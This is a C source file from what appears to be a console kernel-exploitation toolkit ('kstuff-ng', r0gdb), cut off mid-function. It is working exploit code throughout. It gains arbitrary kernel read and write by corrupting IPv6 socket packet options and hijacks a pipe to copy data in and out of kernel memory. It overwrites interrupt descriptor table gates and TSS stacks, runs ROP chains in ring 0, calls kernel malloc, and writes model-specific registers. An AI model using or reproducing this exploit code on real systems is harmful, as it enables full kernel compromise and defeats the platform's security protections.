#include <stdarg.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/ucontext.h>
#include <sys/cpuset.h>
#include <sys/syscall.h>
#include <sys/sysctl.h>
#include <sys/thr.h>
#include <machine/sysarch.h>
#include <signal.h>
#include <errno.h>
#include <netinet/in.h>
#include <netinet/ip6.h>
#include "r0gdb.h"
#include "diag.h"
#include "offsets.h"
#include "../../include/r0gdb-bootstrap.h"

// DIAG: bisect the first r0gdb_kfncall (kmalloc) which crashes before H2b.
extern void klog_printf(const char* fmt, ...);

static inline int gettid(void)
{
    long tid;
    thr_self(&tid);
    return tid;
}

#define WRAPPER(name) ({ void* ans; asm volatile("lea " #name "(%%rip), %0":"=r"(ans)); ans; })

enum {
    R0GDB_CPU_COUNT = 16,
    R0GDB_GADGET_STACK_SIZE = 2048,
    R0GDB_PCPU_STRIDE_OLD = 0x900,
    R0GDB_PCPU_STRIDE_7_PLUS = 0x980,
};

static int master_fd;
static int victim_fd;
static uintptr_t victim_pktopts;
uintptr_t kdata_base;
static int inherited_pipe;

void	*memcpy(void * __restrict, const void * __restrict, size_t);
void	*memset(void *, int, size_t);

static inline int memcmp(const void *s1, const void *s2, size_t n)
{
    const unsigned char *p1 = (const unsigned char *)s1;
    const unsigned char *p2 = (const unsigned char *)s2;
    for (size_t i = 0; i < n; i++)
    {
        if (p1[i] != p2[i])
        {
            return (int)p1[i] - (int)p2[i];
        }
    }
    return 0;
}

ssize_t copyout(void* dst, uint64_t src, size_t count);

uint64_t kread8(uint64_t ptr)
{
    if(inherited_pipe)
    {
        uint64_t value = 0;
        if(copyout(&value, ptr, sizeof(value)) != sizeof(value))
            return 0;
        return value;
    }

    uint64_t offset = 0;
    if(ptr % 4096 >= 4076)
    {
        offset = ptr % 4096 - 4076;
        if(offset >= 12)
            offset = 12;
    }
    else if(ptr % 256 == 255)
        offset = 1;
    char buf[20] = {0};
    *(uint64_t*)buf = ptr - offset;
    setsockopt(master_fd, IPPROTO_IPV6, IPV6_PKTINFO, buf, 20);
    socklen_t l = 20;
    getsockopt(victim_fd, IPPROTO_IPV6, IPV6_PKTINFO, buf, &l);
    return *(uint64_t*)(buf + offset);
}

int kwrite20(uint64_t ptr, uint64_t a, uint64_t b, uint32_t c)
{
    char buf[20] = {0};
    *(uint64_t*)buf = ptr;
    setsockopt(master_fd, IPPROTO_IPV6, IPV6_PKTINFO, buf, 20);
    *(uint64_t*)buf = a;
    *(uint64_t*)(buf + 8) = b;
    *(uint32_t*)(buf + 16) = c;
    return setsockopt(victim_fd, IPPROTO_IPV6, IPV6_PKTINFO, buf, 20);
}

static int set_rthdr_size(int sock, int size)
{
    int len = ((size / 8) - 1) & ~1;
    int sz = (len + 1) * 8;
    char buf[2048] = {0};
    buf[1] = len;
    buf[3] = len / 2;
    return setsockopt(sock, IPPROTO_IPV6, IPV6_RTHDR, buf, sz);
}

uint64_t kmalloc(int sz)
{
    if(sz > 2048)
        return 0;
    if(sz < 32)
        sz = 32;
    kwrite20(victim_pktopts+112, 0, 1, 0);
    kwrite20(victim_pktopts+120, 0, 1, 0);
    set_rthdr_size(victim_fd, sz);
    uint64_t addr = kread8(victim_pktopts+112);
    kwrite20(victim_pktopts+112, 0, 1, 0);
    kwrite20(victim_pktopts+120, 0, 1, 0);
    return addr;
}

int kfree(uint64_t ptr)
{
    kwrite20(victim_pktopts+112, ptr, 0, 0);
    return setsockopt(victim_fd, IPPROTO_IPV6, IPV6_RTHDR, 0, 0);
}

static int the_pipe[2];
uint64_t proc;
uint64_t ofiles;
uint64_t rpipe;

static int init_pipe(void)
{
    if(!inherited_pipe && pipe(the_pipe))
        return -1;
    proc = kread8(offsets.allproc);
    while(proc && (int)kread8(proc+0xbc) != getpid())
        proc = kread8(proc);
    if(!proc)
        goto fail;
    if(inherited_pipe)
        return 0;
    uint64_t fd = kread8(proc+0x48);
    if(!fd)
        goto fail;
    ofiles = kread8(fd);
    if(!ofiles)
        goto fail;
    uint64_t pipe_file = kread8(ofiles+8+48*the_pipe[0]);
    if(!pipe_file)
        goto fail;
    rpipe = kread8(pipe_file);
    if(!rpipe)
        goto fail;
    return 0;
fail:
    if(!inherited_pipe)
    {
        close(the_pipe[0]);
        close(the_pipe[1]);
    }
    return -1;
}

ssize_t copyout(void* dst, uint64_t src, size_t count)
{
    if(kwrite20(rpipe, 0x4000000040000000, 0x4000000000000000, 0))
        __builtin_trap();
    if(kwrite20(rpipe+15, (src<<8)|0x40, src>>56, 0))
        __builtin_trap();
    getpid(); //leaks td_retval offset
    volatile double x = 1; //makes sure PCB_FPUINITDONE is set
    x += 1;
    ssize_t r = read(the_pipe[0], dst, count);
    /* reset pipe to empty (cnt=0) so the dangling kernel buffer ptr left by the
     * copyout isn't dereferenced by a later kernel callout -> async panic (14.00). */
    kwrite20(rpipe, 0, 0x4000000000000000, 0);
    return r;
}

ssize_t copyin(uint64_t dst, const void* src, size_t count)
{
    if(kwrite20(rpipe, 0, 0x4000000000000000, 0))
        __builtin_trap();
    if(kwrite20(rpipe+15, (dst<<8)|0x40, dst>>56, 0))
        __builtin_trap();
    return write(the_pipe[1], src, count);
}

static uint64_t get_thread(void)
{
    int tid = gettid();
    for(uint64_t thr = kread8(proc+16); thr; thr = kread8(thr+16))
        if((int)kread8(thr+0x9c) == tid)
            return thr;
    return 0;
}

static uint8_t og_affinity[16];
static int have_og_affinity = 0;

static int bind_to_some_cpu(int skip, int *get_rv_out, int *get_err_out,
                            uint64_t *mask_lo_out, uint32_t *fail_mask_out,
                            int *last_err_out)
{
    int tid = gettid();
    uint8_t affinity[16] = {0};
    errno = 0;
    int get_rv = cpuset_getaffinity(3, 1, tid, sizeof(affinity), (void*)affinity);
    int get_err = errno;
    uint64_t mask_lo = 0;
    memcpy(&mask_lo, affinity, sizeof(mask_lo));

    if(get_rv_out)
        *get_rv_out = get_rv;
    if(get_err_out)
        *get_err_out = get_err;
    if(mask_lo_out)
        *mask_lo_out = mask_lo;
    if(fail_mask_out)
        *fail_mask_out = 0;
    if(last_err_out)
        *last_err_out = 0;

    if(get_rv != 0)
        return -1;

    uint32_t fail_mask = 0;
    int last_err = 0;
    int skipped = 0;
    for(int bit = 0; bit < (int)(sizeof(affinity) * 8); bit++)
    {
        if(!(affinity[bit / 8] & (1u << (bit % 8))))
            continue;
        if(skipped < skip)
        {
            skipped++;
            continue;
        }
        uint8_t cand[16] = {0};
        cand[bit / 8] = (uint8_t)(1u << (bit % 8));
        errno = 0;
        if(cpuset_setaffinity(3, 1, tid, sizeof(cand), (void*)cand) == 0)
        {
            if(!have_og_affinity)
            {
                memcpy(og_affinity, affinity, sizeof(og_affinity));
                have_og_affinity = 1;
            }
            return 0;
        }
        last_err = errno;
        if(bit < 32)
            fail_mask |= (1u << bit);
    }

    if(fail_mask_out)
        *fail_mask_out = fail_mask;
    if(last_err_out)
        *last_err_out = last_err;
    return -1;
}

void run_in_kernel(struct regs*);

uint64_t kstack;
uint64_t kframe;
uint64_t uretframe;
uint64_t iret;

static int init_run = 0;
static char og_idt1[16];
static char og_idt9[16];
static char og_idt179[16];
static uint64_t og_tss[R0GDB_CPU_COUNT][3];
static uint64_t gadget_stacks[R0GDB_CPU_COUNT];

extern char _start[];
extern char _end[];

static void initialize_gadget_stack(uint64_t gadget_stack)
{
    uint64_t tframe = gadget_stack + 0x1a0;
    //set up trampoline frame
    kwrite20(tframe, iret, 0x20, 0);
    kwrite20(tframe+16, 2, gadget_stack + 0x1c8, 0);
    //set up int179 frames
    kwrite20(gadget_stack+0x408, 0, iret, 0);
    kwrite20(gadget_stack+0x500, offsets.rep_movsb_pop_rbp_ret, 0x20, 0);
    kwrite20(gadget_stack+0x510, 0x40002, gadget_stack+0x408, 0);
}

static int find_current_tss_cpu(void)
{
    uint64_t thread = get_thread();
    if(!thread)
        return -1;
    uint64_t pcpu_stride = (r0gdb_get_fw_version() >> 16) >= 0x700
        ? R0GDB_PCPU_STRIDE_7_PLUS : R0GDB_PCPU_STRIDE_OLD;
    for(int cpu = 0; cpu < R0GDB_CPU_COUNT; cpu++)
        if(kread8(offsets.pcpu_array + cpu * pcpu_stride) == thread)
            return cpu;
    return -1;
}

// Write only the IST slots: the scheduler updates rsp0 on every switch, and putting back a stale one corrupts another thread's kernel stack.
static void write_tss_ists(uint64_t tss, uint64_t ist3, uint64_t ist4, uint64_t ist6)
{
    uint64_t ist34[2] = {ist3, ist4};
    copyin(tss + 0x34, ist34, sizeof(ist34)); // IST3, IST4
    copyin(tss + 0x4c, &ist6, sizeof(ist6));  // IST6
}

static int r0gdb_setup(void)
{
    if(init_run)
        return 0;
    static unsigned int setup_fail_logged;
    //mlock all our code & data
    const size_t image_size = (size_t)((uintptr_t)_end - (uintptr_t)_start);
    mlock(_start, image_size);
    for(size_t i = 0; i < image_size; i += 4096)
        *(volatile char*)(_start+i);
    // Keep the tracing thread on one allowed scheduler CPU, then derive its
    // APIC/TSS slot from pcpu instead of assuming a fixed CPU-to-APIC map.
    // On early boot, lower CPUs (e.g. 0-8) can return EPERM even when
    // cpuset_getaffinity reports 0xffff, so try every bit in the mask.
    int bind_get_rv = 0, bind_get_err = 0, bind_last_err = 0;
    uint64_t bind_mask_lo = 0;
    uint32_t bind_fail_mask = 0;
    if(bind_to_some_cpu(0, &bind_get_rv, &bind_get_err, &bind_mask_lo,
                        &bind_fail_mask, &bind_last_err))
    {
        if(!(setup_fail_logged & 1u))
        {
            setup_fail_logged |= 1u;
            klog_printf("kstuff-ng: r0gdb_setup: bind_to_some_cpu failed (tid=%d get_rv=%d get_err=%d mask=0x%lx fail_mask=0x%x last_err=%d)\n",
                gettid(), bind_get_rv, bind_get_err, (unsigned long)bind_mask_lo,
                bind_fail_mask, bind_last_err);
        }
        return -1;
    }
    int active_cpu = find_current_tss_cpu();
    if(active_cpu < 0)
    {
        if(!(setup_fail_logged & 2u))
        {
            setup_fail_logged |= 2u;
            klog_printf("kstuff-ng: r0gdb_setup: find_current_tss_cpu failed (tid=%d thread=0x%lx)\n",
                gettid(), (unsigned long)get_thread());
        }
        return -1;
    }
    //resolve addresses
    iret = offsets.doreti_iret;
    volatile uint64_t add_rsp_0xe8_iret = offsets.add_rsp_iret;
    // Every CPU needs private IST storage because the IDT gates are global.
    for(int cpu = 0; cpu < R0GDB_CPU_COUNT; cpu++)
    {
        if(!gadget_stacks[cpu])
            gadget_stacks[cpu] = kmalloc(R0GDB_GADGET_STACK_SIZE);
        if(!gadget_stacks[cpu])
        {
            if(!(setup_fail_logged & 4u))
            {
                setup_fail_logged |= 4u;
                klog_printf("kstuff-ng: r0gdb_setup: gadget_stack alloc failed (cpu=%d pktopts=0x%lx)\n",
                    cpu, (unsigned long)victim_pktopts);
            }
            return -1;
        }
        for(int previous = 0; previous < cpu; previous++)
            if(gadget_stacks[previous] == gadget_stacks[cpu])
            {
                if(!(setup_fail_logged & 8u))
                {
                    setup_fail_logged |= 8u;
                    klog_printf("kstuff-ng: r0gdb_setup: duplicate gadget_stack (cpu=%d prev=%d addr=0x%lx)\n",
                        cpu, previous, (unsigned long)gadget_stacks[cpu]);
                }
                return -1;
            }
        initialize_gadget_stack(gadget_stacks[cpu]);
    }
    for(int cpu = 0; cpu < R0GDB_CPU_COUNT; cpu++)
    {
        uint64_t tss_for_cpu = offsets.tss_array + cpu * 0x68;
        uint64_t gadget_stack = gadget_stacks[cpu];
        copyout(og_tss[cpu], tss_for_cpu + 0x34, 16);
        copyout(&og_tss[cpu][2], tss_for_cpu + 0x4c, 8);
        if(cpu == active_cpu)
            kstack = og_tss[cpu][1] - 0x28;
        write_tss_ists(tss_for_cpu, gadget_stack + 0xe0, gadget_stack + 0x1f0, gadget_stack + 0x440);
    }
    uint64_t active_stack = gadget_stacks[active_cpu];
    kframe = active_stack + 0x1c8;
    uretframe = active_stack + 0x2b0;
    //set up gates
    volatile char* addr = (void*)&add_rsp_0xe8_iret;
    char gate[16] = {0};
    gate[0] = addr[0];
    gate[1] = addr[1];
    gate[2] = 0x20;
    gate[4] = 4;
    gate[5] = 0x8e;
    gate[6] = addr[2];
    gate[7] = addr[3];
    gate[8] = addr[4];
    gate[9] = addr[5];
    gate[10] = addr[6];
    gate[11] = addr[7];
    copyout(og_idt1, offsets.idt+1*16, 16);
    copyout(og_idt9, offsets.idt+9*16, 16);
    copyout(og_idt179, offsets.idt+179*16, 16);
    copyin(offsets.idt+1*16, gate, 16);
    gate[4] = 3;
    gate[5] = 0xee;
    copyin(offsets.idt+9*16, gate, 16);
    gate[4] = 6;
    copyin(offsets.idt+179*16, gate, 16);
    init_run = 1;
    LOAD_LOG("kstuff-ng: DIAG SET_OK r0gdb_setup done (idt gates installed)\n"); diag_settle(150000);
    return 0;
}

static void r0gdb_restore_gates(void)
{
    for(int cpu = 0; cpu < R0GDB_CPU_COUNT; cpu++)
    {
        uint64_t tss_for_cpu = offsets.tss_array + cpu * 0x68;
        write_tss_ists(tss_for_cpu, og_tss[cpu][0], og_tss[cpu][1], og_tss[cpu][2]);
    }

    copyin(offsets.idt+1*16, og_idt1, 16);
    copyin(offsets.idt+9*16, og_idt9, 16);
    copyin(offsets.idt+179*16, og_idt179, 16);
}

static int set_user_gsbase(uint64_t base);
static __attribute__((noinline)) int set_user_gsbase_swap(uint64_t base, uint64_t* prev_out, int* have_prev_out);
static int restore_user_gsbase(uint64_t base);

// 14.xx never delivers a kernel-mode #DB, so return to user by ret into add_rsp_iret with the user iret frame placed 0xe8 above it.
static void run_in_kernel_rop(struct regs* regs, uint64_t chain)
{
    uint64_t tail = offsets.add_rsp_iret;
    copyin(chain, &tail, sizeof(tail));
    uint64_t saved_uretframe = uretframe;
    uretframe = chain + 8 + 0xe8;
    regs->rsp = chain;
    regs->eflags = 0x2;
    run_in_kernel(regs);
    uretframe = saved_uretframe;
}

int r0gdb_rop_mode(void)
{
    static int mode = -1;
    if(mode < 0)
    {
        uint32_t ver = r0gdb_get_fw_version();
        if(ver == 0)
            return 0;
        mode = (ver >> 16) >= 0x1400;
    }
    return mode;
}

// The chain sits deep in our own kernel stack: uma needs more room than an IST page, and the copyin syscalls run before int9 never reach that far down.
static uint64_t rop_kfncall(uint64_t fn, const uint64_t* args)
{
    static int cpu = -1;
    if(r0gdb_setup())
        return 0;
    if(cpu < 0)
    {
        int found = find_current_tss_cpu();
        if(found < 0)
            return 0;
        cpu = found;
    }
    uint64_t rsp0 = 0;
    if(copyout(&rsp0, offsets.tss_array + (uint64_t)cpu * 0x68 + 4, sizeof(rsp0)) != sizeof(rsp0) || !rsp0)
        return 0;
    uint64_t saved_gsbase = 0;
    int have_saved_gs = 0;
    // int9 enters ring 0 without swapgs, so kernel code runs on the user GS base.
    if(set_user_gsbase_swap(offsets.pcpu_array + (uint64_t)cpu * R0GDB_PCPU_STRIDE_7_PLUS,
                            &saved_gsbase, &have_saved_gs))
        return 0;
    struct regs regs = {0};
    regs.rip = fn;
    regs.rdi = args[0];
    regs.rsi = args[1];
    regs.rdx = args[2];
    regs.rcx = args[3];
    regs.r8 = args[4];
    regs.r9 = args[5];
    run_in_kernel_rop(&regs, ((rsp0 - 0x2000) & ~0xfull) | 8);
    if(have_saved_gs)
        (void)restore_user_gsbase(saved_gsbase);
    return regs.rax;
}

static int restore_allowed_affinity_subset(int tid, const uint8_t target[16],
                                           uint64_t *allowed_lo_out,
                                           int *last_err_out)
{
    uint8_t allowed[16] = {0};
    int ok_count = 0;
    int last_err = 0;

    for(int bit = 0; bit < (int)(sizeof(allowed) * 8); bit++)
    {
        if(!(target[bit / 8] & (1u << (bit % 8))))
            continue;
        uint8_t cand[16] = {0};
        cand[bit / 8] = (uint8_t)(1u << (bit % 8));
        errno = 0;
        if(cpuset_setaffinity(3, 1, tid, sizeof(cand), (void*)cand) == 0)
        {
            allowed[bit / 8] |= cand[bit / 8];
            ok_count++;
        }
        else
        {
            last_err = errno;
        }
    }

    if(allowed_lo_out)
        memcpy(allowed_lo_out, allowed, sizeof(*allowed_lo_out));

    if(ok_count == 0)
    {
        if(last_err_out)
            *last_err_out = last_err;
        return -1;
    }

    if(ok_count == 1)
        return 0;

    errno = 0;
    if(cpuset_setaffinity(3, 1, tid, sizeof(allowed), (void*)allowed) == 0)
        return 0;

    if(last_err_out)
        *last_err_out = errno;
    return -1;
}

void r0gdb_restore_affinity(void)
{
    if(!have_og_affinity)
        return;
    int tid = gettid();
    errno = 0;
    if(cpuset_setaffinity(3, 1, tid, sizeof(og_affinity), (void*)og_affinity) != 0)
    {
        int direct_err = errno;
        uint64_t allowed_lo = 0;
        int fb_err = 0;
        if(restore_allowed_affinity_subset(tid, og_affinity, &allowed_lo, &fb_err) != 0)
        {
            uint64_t mask_lo = 0;
            memcpy(&mask_lo, og_affinity, sizeof(mask_lo));
            klog_printf("kstuff-ng: r0gdb_restore_affinity failed (tid=%d mask=0x%lx err=%d allowed=0x%lx fb_err=%d)\n",
                tid, (unsigned long)mask_lo, direct_err,
                (unsigned long)allowed_lo, fb_err);
            return;
        }
    }
    have_og_affinity = 0;
}

void r0gdb_cleanup(void)
{
    if (!init_run)
    {
        r0gdb_restore_affinity();
        return;
    }
    // ROP mode never cleared TF from SFMASK, so there is nothing to put back.
    if(!r0gdb_rop_mode())
        r0gdb_wrmsr(0xc0000084, r0gdb_rdmsr(0xc0000084) | 0x100);
    r0gdb_restore_gates();
    r0gdb_restore_affinity();
}

uint64_t r0gdb_rdmsr(uint32_t ecx)
{
    struct regs regs = {0};
    regs.rip = offsets.rdmsr_start;
    regs.rsp = kstack;
    regs.rcx = ecx;
    regs.eflags = 0x102;
    run_in_kernel(&regs);
    return regs.rdx << 32 | regs.rax;
}

void r0gdb_wrmsr(uint32_t ecx, uint64_t value)
{
    struct regs regs = {0};
    regs.rip = offsets.wrmsr_ret;
    regs.rsp = kstack;
    regs.rcx = ecx;
    regs.rax = value;
    regs.rdx = value >> 32;
    regs.eflags = 0x102;
    run_in_kernel(&regs);
}

uint64_t r0gdb_read_cr3(void)
{
    if(r0gdb_rop_mode())
    {
        // savectx entered at its cr0 read stores cr0-cr4 (cr3 at +0x68) into rdi and returns; it sits in the entry region whose offsets match across 14.xx.
        static uint64_t ctx;
        if(!ctx)
            ctx = kmalloc(0x200);
        uint64_t args[6] = {ctx};
        if(!ctx || !rop_kfncall(kdata_base - 0xa95c0d, args))
            return 0;
        return kread8(ctx + 0x68);
    }
    struct regs regs = {0};
    regs.rip = offsets.mov_rax_cr3;
    regs.rsp = kstack;
    regs.eflags = 0x102;
    run_in_kernel(&regs);
    return regs.rax;
}

#if KSTUFF_RIK_PROBE
// Bisects kernel exec on 14.00 without #DB: int9 trampoline, ROP return, kernel GS, then a real kernel malloc.
int r0gdb_rik_probe(void)
{
    if(r0gdb_setup())
        return -1;
    klog_printf("kstuff-ng: RIK0 setup ok kstack=0x%lx kframe=0x%lx uretframe=0x%lx iret=0x%lx\n",
        (unsigned long)kstack, (unsigned long)kframe, (unsigned long)uretframe, (unsigned long)iret); diag_settle(150000);

    // No TF: doreti's iretq consumes uretframe straight back to user, so only int9 + IST3 + the trampoline run.
    struct regs regs = {0};
    regs.rip = offsets.doreti_iret;
    regs.rsp = uretframe;
    regs.eflags = 0x2;
    run_in_kernel(&regs);
    klog_printf("kstuff-ng: RIK1 int9 trampoline ok (no #DB)\n"); diag_settle(150000);

    // The chain lives on the active CPU's original #DB IST stack, unused while r0gdb owns IST4; kstack is 8 mod 16 so callees see a normal entry alignment.
    uint64_t chain = kstack - 0x800;
    memset(&regs, 0, sizeof(regs));
    regs.rip = offsets.wrmsr_ret + 2; /* bare ret */
    regs.rax = 0x1111;
    run_in_kernel_rop(&regs, chain);
    klog_printf("kstuff-ng: RIK2 ROP return ok rax=0x%llx (expect 0x1111)\n", regs.rax); diag_settle(150000);

    // int9 enters CPL0 without swapgs, so kernel code sees the user GS base; point it at our CPU's pcpu.
    int cpu = find_current_tss_cpu();
    uint64_t pcpu = offsets.pcpu_array + (uint64_t)cpu * R0GDB_PCPU_STRIDE_7_PLUS;
    if(cpu < 0 || set_user_gsbase(pcpu))
    {
        klog_printf("kstuff-ng: RIK3 set_user_gsbase failed cpu=%d\n", cpu); diag_settle(150000);
        r0gdb_restore_gates();
        init_run = 0;
        return -2;
    }
    klog_printf("kstuff-ng: RIK3 user gsbase=pcpu cpu=%d pcpu=0x%lx curthread=0x%lx\n",
        cpu, (unsigned long)pcpu, (unsigned long)kread8(pcpu)); diag_settle(150000);

    memset(&regs, 0, sizeof(regs));
    regs.rip = offsets.wrmsr_ret + 2;
    run_in_kernel_rop(&regs, chain);
    klog_printf("kstuff-ng: RIK4 ROP return with kernel gs ok\n"); diag_settle(150000);

    // The IST page may be too shallow for uma, so run malloc on our own kernel stack, deep enough that the copyin syscalls before int9 can't reach the chain.
    uint64_t rsp0 = 0;
    copyout(&rsp0, offsets.tss_array + (uint64_t)cpu * 0x68 + 4, sizeof(rsp0));
    uint64_t td_chain = ((rsp0 - 0x2000) & ~0xfull) | 8;
    klog_printf("kstuff-ng: RIK7 rsp0=0x%lx td_chain=0x%lx\n", (unsigned long)rsp0, (unsigned long)td_chain); diag_settle(150000);
    for(int i = 0; i < 2; i++)
    {
        memset(&regs, 0, sizeof(regs));
        regs.rip = offsets.malloc;
        regs.rdi = 0x100;
        regs.rsi = offsets.M_something;
        regs.rdx = 1; /* M_NOWAIT: IF is clear for the whole call */
        run_in_kernel_rop(&regs, td_chain);
        klog_printf("kstuff-ng: RIK8.%d kernel malloc(0x100) = 0x%llx\n", i, regs.rax); diag_settle(150000);
    }

    r0gdb_restore_gates();
    init_run = 0;
    klog_printf("kstuff-ng: RIK6 gates restored\n"); diag_settle(150000);
    return 0;
}
#endif

uint64_t trace_frame_size = 168;
uint64_t trace_base;
uint64_t trace_start;
uint64_t trace_end;
void(*trace_prog)(uint64_t*);
extern char ret2trace[];
static uint64_t uretframe_for_trace[5];
static int trace_ready;
static char* trace_mapping;
static size_t trace_mapping_size;

static int r0gdb_trace(size_t trace_size)
{
    static int tracing;
    if(!tracing)
    {
        if(r0gdb_setup())
            goto fail_trace_setup;
        LOAD_LOG("kstuff-ng: DIAG TRC_SETUP_OK calling first run_in_kernel (wrmsr MSR_SF_MASK)\n"); diag_settle(150000);
        r0gdb_wrmsr(0xc0000084, r0gdb_rdmsr(0xc0000084) & -0x101);
        LOAD_LOG("kstuff-ng: DIAG TRC_MSR_OK run_in_kernel works\n"); diag_settle(150000);
        char* stack = mmap(0, 16384, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
        if(stack == MAP_FAILED)
            goto fail_trace_setup;
        stack[0] = 1;
        if(mlock(stack, 16384))
        {
            munmap(stack, 16384);
            goto fail_trace_setup;
        }
        /*uint64_t urf[5] = {(uintptr_t)ret2trace, 0x43, 2, (uintptr_t)stack+16384, 0x3b};
        copyin(uretframe, urf, sizeof(urf));*/
        uretframe_for_trace[0] = (uintptr_t)ret2trace;
        uretframe_for_trace[1] = 0x43;
        uretframe_for_trace[2] = 2;
        uretframe_for_trace[3] = (uintptr_t)stack + 16384;
        uretframe_for_trace[4] = 0x3b;
        if(copyin(uretframe, uretframe_for_trace, sizeof(uretframe_for_trace)) != sizeof(uretframe_for_trace))
        {
            munmap(stack, 16384);
            goto fail_trace_setup;
        }
        tracing = 1;
        trace_ready = 1;
    }

    if(trace_mapping && trace_mapping_size == trace_size)
    {
        trace_base = (uint64_t)trace_mapping;
        trace_start = trace_base;
        trace_end = trace_base + trace_mapping_size;
        return 0;
    }

    char* tracebuf = 0;
    if(trace_size)
    {
        tracebuf = mmap(0, trace_size, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
        if(tracebuf == MAP_FAILED)
            return -1;
    }
    for(size_t i = 0; i < trace_size; i += 4096)
        tracebuf[i] = 0;
    if(trace_size && mlock(tracebuf, trace_size))
    {
        munmap(tracebuf, trace_size);
        return -1;
    }

    char* old_mapping = trace_mapping;
    size_t old_mapping_size = trace_mapping_size;
    trace_mapping = tracebuf;
    trace_mapping_size = trace_size;
    trace_base = (uint64_t)tracebuf;
    trace_start = trace_base;
    trace_end = trace_base + trace_size;

    if(old_mapping)
    {
        munlock(old_mapping, old_mapping_size);
        munmap(old_mapping, old_mapping_size);
    }
    return 0;

fail_trace_setup:
    trace_ready = 0;
    uretframe_for_trace[0] = 0;
    trace_base = 0;
    trace_start = 0;
    trace_end = 0;
    return -1;
}

static void clear_tf(int sig, siginfo_t* s, void* o_uc)
{
    ucontext_t* uc = (ucontext_t*)o_uc;
    mcontext_t* mc = (mcontext_t*)(((char*)&uc->uc_mcontext)+48); // wtf??
    mc->mc_rflags &= -257;
}

static int r0gdb_instrument(size_t size)
{
    static int instrumented = 0;
    if(instrumented)
        return 0;
    if(r0gdb_trace(size))
        return -1;
    struct sigaction sa = {
        .sa_sigaction = clear_tf,
        .sa_flags = SA_SIGINFO
    };
    sigaction(SIGTRAP, &sa, 0);
    instrumented = 1;
    return 0;
}

void kmemcpy(void* dst, const void* src, size_t sz);

static int set_trace(void)
{
    if(!trace_ready || !uretframe_for_trace[0])
        return -1;
    kmemcpy((void*)uretframe, uretframe_for_trace, sizeof(uretframe_for_trace));
    uint64_t q;
    asm volatile("pop %0\npushfq\norb $1, 1(%%rsp)\npopfq\npush %0":"=r"(q));
    return 0;
}

static void untrace_fn(uint64_t* regs)
{
    uint64_t rsp = regs[3];
    uint64_t ret_gadget = offsets.nop_ret;
    uint64_t frame[6] = {iret, ret_gadget, 0x20, regs[2], rsp, 0};
    rsp -= 0x30;
    kmemcpy((void*)rsp, frame, 48);
    regs[3] = rsp;
    regs[2] &= -257;
}

#define SKIP_SCHEDULER\
    if(regs[0] == offsets.cpu_switch)\
    {\
        untrace_fn(regs);\
        return;\
    }

static uint64_t sys_getpid;

static uint64_t fncall_fn = 0;
static uint64_t fncall_args[6];
static uint64_t fncall_ans = 0;

static void getpid_to_fncall(uint64_t* regs)
{
    SKIP_SCHEDULER
    if(regs[0] == sys_getpid)
    {
        regs[0] = fncall_fn;
        regs[12] = fncall_args[0];
        regs[11] = fncall_args[1];
        regs[7] = fncall_args[2];
        regs[6] = fncall_args[3];
        regs[13] = fncall_args[4];
        regs[14] = fncall_args[5];
        untrace_fn(regs);
    }
    else if(regs[0] == offsets.syscall_after)
    {
        fncall_ans = regs[5];
        regs[5] = 0;
        regs[2] &= -257;
    }
}

uint64_t r0gdb_kfncall(uint64_t fn, ...)
{
    va_list args;
    va_start(args, fn);
    for(int i = 0; i < 6; i++)
        fncall_args[i] = va_arg(args, uint64_t);
    va_end(args);
    if(r0gdb_rop_mode())
        return rop_kfncall(fn, fncall_args);
    fncall_fn = fn;
    if(r0gdb_instrument(0))
        return 0;
    void(*p_getpid)(void) = WRAPPER(getpid);
    trace_prog = getpid_to_fncall;
    if(!sys_getpid)
        kmemcpy(&sys_getpid, (void*)(offsets.sysents + 48*SYS_getpid + 8), 8);
    if(set_trace())
    {
        trace_prog = 0;
        return 0;
    }
    p_getpid();
    return fncall_ans;
}

uint64_t r0gdb_kmalloc(size_t sz)
{
    //return r0gdb_kfncall(offsets.malloc, sz, offsets.M_something, 2 /* M_WAITOK */);
    return r0gdb_kfncall(offsets.malloc, sz, offsets.M_something, 1 /* M_NOWAIT */);
}

static __attribute__((noinline)) int set_user_gsbase_swap(uint64_t base, uint64_t* prev_out, int* have_prev_out)
{
    // unlike sysarch(AMD64_SET_GSBASE), setcontext does not check if the base is below VM_MAXUSER_ADDRESS
    uint64_t data[0x4c0 / 8];
    volatile int resumed = 0;

    if (have_prev_out)
        *have_prev_out = 0;

    if (getcontext((void*)data))
        return -1;

    if (resumed)
        return 0;

    if (prev_out)
    {
        if (data[0xd0 / 8] & 2)
        {
            *prev_out = data[0x488 / 8];
            if (have_prev_out)
                *have_prev_out = 1;
        }
        else if (sysarch(AMD64_GET_GSBASE, prev_out) == 0)
        {
            if (have_prev_out)
                *have_prev_out = 1;
        }
    }

    resumed = 1;
    data[0xd0 / 8] |= 2;     // mc_flags |= _MC_HASBASES
    data[0x488 / 8] = base;  // mc_gsbase

    if (setcontext((void*)data))
        return -1;

    __builtin_unreachable();
}

static int set_user_gsbase(uint64_t base)
{
    return set_user_gsbase_swap(base, 0, 0);
}

static int restore_user_gsbase(uint64_t base)
{
    if (base < 0x0000800000000000ull && sysarch(AMD64_SET_GSBASE, &base) == 0)
        return 0;
    return set_user_gsbase(base);
}

static uint64_t syscall_cfi_table_traced_sy_call = 0;
static uint64_t syscall_cfi_table_base_or_end = 0;
static int syscall_cfi_table_is_end = 0;
static int trace_find_syscall_cfi_table_base_or_end_start_checks = 0;
static void trace_find_syscall_cfi_table_base_or_end(uint64_t* regs) 
{
    static uint64_t prev_frame[168 / 8]; // trace_frame_size
    
    // find the `sub reg, reg` to get the cfi table base/end
    // on older fws its: `sub     reg (sy_call addr), reg (cfi table base)`
    // on newer fws its: `sub     reg (cfi table end), reg (sy_call addr)`

    SKIP_SCHEDULER
    if (regs[0] == offsets.syscall_before) 
    {
        // using this to avoid dealing with potential false positives from the cpu_fetch_syscall_args cfi check
        // which is in the same table as the sy_calls and is checked before
        trace_find_syscall_cfi_table_base_or_end_start_checks = 1;
    }
    if (!trace_find_syscall_cfi_table_base_or_end_start_checks)
        return;

    if (regs[0] == syscall_cfi_table_traced_sy_call) 
    {
        // we are too late, stop tracing
        regs[2] &= ~0x100;
        return;
    }

    int instruction_len = regs[0] - prev_frame[0];
    int rsp_diff = regs[3] - prev_frame[3];
    if (instruction_len == 3 && rsp_diff == 0) 
    {
        for (int i = 5; i <= 20; i++) 
        {
